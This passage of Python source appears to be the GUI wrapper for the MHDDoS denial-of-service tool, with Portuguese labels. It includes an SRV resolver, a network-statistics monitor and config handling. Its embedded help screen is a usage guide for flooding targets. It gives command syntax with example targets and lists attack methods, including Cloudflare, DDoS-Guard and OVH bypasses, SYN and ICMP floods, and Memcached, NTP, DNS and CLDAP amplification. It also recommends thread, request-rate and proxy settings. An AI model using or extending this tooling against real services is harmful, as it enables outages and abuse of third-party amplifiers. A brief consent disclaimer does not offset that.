                domain_clean = domain.replace('https://', '').replace('http://', '')
                if "/" in domain_clean:
                    domain_clean = domain_clean.split("/")[0]
                
                self.log("INFO", f"Resolvendo SRV para {domain_clean}...")
                info = ToolsConsole.ts_srv(domain_clean)
                
                result = (
                    f"TeamSpeak SRV para {domain_clean}:\n"
                    f"TCP: {info.get('_tsdns._tcp.', 'Not found')}\n"
                    f"UDP: {info.get('_ts3._udp.', 'Not found')}\n"
                )
                self.log("INFO", result)
            except Exception as e:
                self.log("ERROR", f"Erro ao executar TSSRV: {e}")
        
        threading.Thread(target=run, daemon=True).start()

    def _toggle_dstat(self):
        """Alterna DSTAT - Estatísticas em tempo real"""
        if not self.dstat_running:
            self.dstat_running = True
            self.dstat_btn.configure(text="Parar DSTAT", fg_color="#8b0000", hover_color="#a00000")
            self._run_dstat()
        else:
            self.dstat_running = False
            self.dstat_btn.configure(text="Iniciar DSTAT")

    def _run_dstat(self):
        """Executa DSTAT - Estatísticas de rede em tempo real"""
        def run():
            ld = net_io_counters(pernic=False)
            while self.dstat_running:
                try:
                    _time.sleep(1)
                    od = ld
                    ld = net_io_counters(pernic=False)
                    t = [(last - now) for now, last in zip(od, ld)]
                    
                    def humanbytes(bytes_val):
                        for unit in ['B', 'KB', 'MB', 'GB']:
                            if bytes_val < 1024.0:
                                return f"{bytes_val:.2f} {unit}"
                            bytes_val /= 1024.0
                        return f"{bytes_val:.2f} TB"
                    
                    def humanformat(num):
                        if num >= 1_000_000:
                            return f"{num/1_000_000:.2f}M"
                        elif num >= 1_000:
                            return f"{num/1_000:.2f}K"
                        return str(num)
                    
                    result = (
                        f"[DSTAT] Bytes Enviados: {humanbytes(t[0])}\n"
                        f"[DSTAT] Bytes Recebidos: {humanbytes(t[1])}\n"
                        f"[DSTAT] Pacotes Enviados: {humanformat(t[2])}\n"
                        f"[DSTAT] Pacotes Recebidos: {humanformat(t[3])}\n"
                        f"[DSTAT] Erros In: {t[4]}\n"
                        f"[DSTAT] Erros Out: {t[5]}\n"
                        f"[DSTAT] Drop In: {t[6]}\n"
                        f"[DSTAT] Drop Out: {t[7]}\n"
                        f"[DSTAT] CPU: {cpu_percent()}%\n"
                        f"[DSTAT] Memória: {virtual_memory().percent}%\n"
                    )
                    self.log("INFO", result)
                except Exception as e:
                    self.log("ERROR", f"Erro no DSTAT: {e}")
                    break
        
        threading.Thread(target=run, daemon=True).start()

    def _show_docs(self):
        top = ctk.CTkToplevel(self)
        top.title("Documentação e Sugestões - MHDDoS")
        top.geometry("800x600")
        frame = ctk.CTkFrame(top)
        frame.pack(fill="both", expand=True, padx=10, pady=10)
        txt = tk.Text(frame, wrap="word", bg="#0b0f0a", fg="#dcdcdc", insertbackground="#dcdcdc", font=("Consolas", 10))
        scr = ctk.CTkScrollbar(frame, command=txt.yview)
        txt.configure(yscrollcommand=scr.set)
        txt.pack(side="left", fill="both", expand=True)
        scr.pack(side="right", fill="y")
        docs = (
            "=== MHDDoS - Documentação e Guia de Uso ===\n\n"
            "COMO USAR A INTERFACE GUI:\n\n"
            "1) Layer 7: METHOD URL SOCKS_TYPE THREADS PROXY_FILE RPC DURATION\n"
            "   Exemplo: GET https://exemplo.com 0 250 http.txt 100 60\n\n"
            "2) Layer 4: METHOD IP:PORT THREADS DURATION [SOCKS_TYPE PROXY_FILE]\n"
            "   Exemplo (sem proxy): TCP 1.2.3.4:80 250 60\n"
            "   Exemplo (com proxy): TCP 1.2.3.4:80 250 60 0 http.txt\n\n"
            "SUGESTÕES DE MÉTODOS COMUNS:\n\n"
            "💣 LAYER 7 (HTTP/HTTPS):\n"
            "  • GET/POST - Ataques simples em HTTP/HTTPS\n"
            "  • CFB/CFBUAM - Para sites protegidos por Cloudflare\n"
            "  • OVH - Bypass para servidores OVH\n"
            "  • STRESS - Envia pacotes HTTP com alto volume de bytes\n"
            "  • DYN - Usa subdomínios aleatórios\n"
            "  • SLOW - Método Slowloris (conexões lentas)\n"
            "  • GSB - Google Project Shield Bypass\n"
            "  • DGB - DDoS Guard Bypass\n"
            "  • AVB - Arvan Cloud Bypass\n"
            "  • BOMB - Usa bombardier (requer instalação)\n"
            "  • TOR - Para sites .onion\n\n"
            "🧨 LAYER 4 (TCP/UDP):\n"
            "  • TCP/UDP - Flood básico de conexões\n"
            "  • SYN - SYN Flood (requer permissões especiais)\n"
            "  • OVH-UDP - Bypass OVH com UDP\n"
            "  • ICMP - Ping flood (Layer 3, requer sudo no Linux)\n"
            "  • TS3 - TeamSpeak 3 Status Ping\n"
            "  • FIVEM/FIVEM-TOKEN - FiveM Server Attack\n"
            "  • MINECRAFT/MCPE - Minecraft Server Attack\n"
            "  • AMPLIFICAÇÃO (requer spoofable servers):\n"
            "    - MEM (Memcached)\n"
            "    - NTP (NTP)\n"
            "    - DNS (DNS)\n"
            "    - CHAR (Chargen)\n"
            "    - CLDAP (Cldap)\n"
            "    - ARD (Apple Remote Desktop)\n"
            "    - RDP (Remote Desktop Protocol)\n\n"
            "⚙️ TOOLS (via CLI: python start.py TOOLS):\n"
            "  • CFIP - Encontrar IP real de sites com Cloudflare\n"
            "  • DNS - Mostrar registros DNS de sites\n"
            "  • TSSRV - TeamSpeak SRV Resolver\n"
            "  • PING - Ping de servidores\n"
            "  • CHECK - Verificar status de websites\n"
            "  • DSTAT - Mostrar bytes recebidos/enviados\n\n"
            "CONFIGURAÇÕES RECOMENDADAS:\n"
            "  • Threads: 250-500 para testes, ajuste conforme seu hardware\n"
            "  • RPC (L7): 50-100 (não exceda 100)\n"
            "  • Duração: Ajuste conforme necessidade (60s para testes)\n"
            "  • Proxy Type (Socks):\n"
            "    0 = Todos os tipos no config.json\n"
            "    1 = HTTP\n"
            "    4 = SOCKS4\n"
            "    5 = SOCKS5\n"
            "    6 = Aleatório\n\n"
            "NOTAS IMPORTANTES:\n"
            "  • Alguns métodos Layer 4 (SYN, ICMP, amplificação) exigem\n"
            "    permissões elevadas (executar com sudo no Linux)\n"
            "  • Método BOMB requer bombardier instalado\n"
            "  • Métodos de amplificação precisam de servidores spoofable\n"
            "  • Mantenha listas de proxy atualizadas em files/proxies/\n"
            "  • Se a lista de proxy estiver vazia, o ataque roda sem proxies\n"
            "  • Não ataque sites sem consentimento do proprietário!\n\n"
            "DEVELOPED BY @DZK\n"
        )
        txt.insert("end", docs)
        txt.config(state="disabled")

    def _on_theme_change(self, _evt=None):
        mode = self.theme_cb.get()
        ctk.set_appearance_mode(mode)
        self._save_config()

    def _on_scale_change(self, _evt=None):
        val = self.scale_cb.get().replace('%', '')
        try:
            f = int(val) / 100.0
            ctk.set_widget_scaling(f)
            self._save_config()
        except Exception:
            pass

    def _load_config(self):
        if not self.config_path.exists():
            return
        try:
            self.last_config = json.loads(self.config_path.read_text(encoding="utf-8"))
        except Exception:
            self.last_config = {}
        cfg = self.last_config
        # Restaura campos principais
        for key, widget in [
            ("target", self.target_entry),
            ("threads", self.threads_entry),
            ("duration", self.duration_entry),
            ("socks_l7", self.socks_entry),
            ("proxy_l7", self.proxy_entry),
            ("rpc", self.rpc_entry),
            ("socks_l4", self.socks_l4_entry),
            ("proxy_l4", self.proxy_l4_entry),
        ]:
            val = cfg.get(key)
            if val:
                try:
                    widget.delete(0, "end")
                    widget.insert(0, str(val))
                except Exception:
                    pass
        # Métodos
        if cfg.get("method_l7") and cfg["method_l7"] in self.layer7_methods:
            self.method_l7_cb.set(cfg["method_l7"])
        if cfg.get("method_l4") and cfg["method_l4"] in self.layer4_methods:
            self.method_l4_cb.set(cfg["method_l4"])
        if cfg.get("active_tab") in ("Layer 7", "Layer 4"):
            self.tabs.set(cfg["active_tab"])
        # Tema e escala
        if cfg.get("theme"):
            self.theme_cb.set(cfg["theme"])
            ctk.set_appearance_mode(cfg["theme"])
        if cfg.get("scale"):
            self.scale_cb.set(cfg["scale"])
            try:
                f = int(cfg["scale"].replace('%', '')) / 100.0
                ctk.set_widget_scaling(f)
            except Exception:
                pass

    def _save_config(self):
        cfg = {
            "target": self.target_entry.get(),
            "threads": self.threads_entry.get(),
            "duration": self.duration_entry.get(),
            "socks_l7": self.socks_entry.get() if hasattr(self, "socks_entry") else "",
            "proxy_l7": self.proxy_entry.get() if hasattr(self, "proxy_entry") else "",
            "rpc": self.rpc_entry.get() if hasattr(self, "rpc_entry") else "",
            "socks_l4": self.socks_l4_entry.get() if hasattr(self, "socks_l4_entry") else "",
            "proxy_l4": self.proxy_l4_entry.get() if hasattr(self, "proxy_l4_entry") else "",
            "method_l7": self.method_l7_cb.get() if hasattr(self, "method_l7_cb") else "",
            "method_l4": self.method_l4_cb.get() if hasattr(self, "method_l4_cb") else "",
            "active_tab": self.tabs.get() if hasattr(self, "tabs") else "Layer 7",
            "theme": self.theme_cb.get() if hasattr(self, "theme_cb") else "Dark",
            "scale": self.scale_cb.get() if hasattr(self, "scale_cb") else "100%",
        }
        try:
            self.config_path.write_text(json.dumps(cfg, ensure_ascii=False, indent=2), encoding="utf-8")
        except Exception:
            pass


def main():
    app = MHDDoSGUI()
    app.mainloop()


if __name__ == "__main__":
    main()


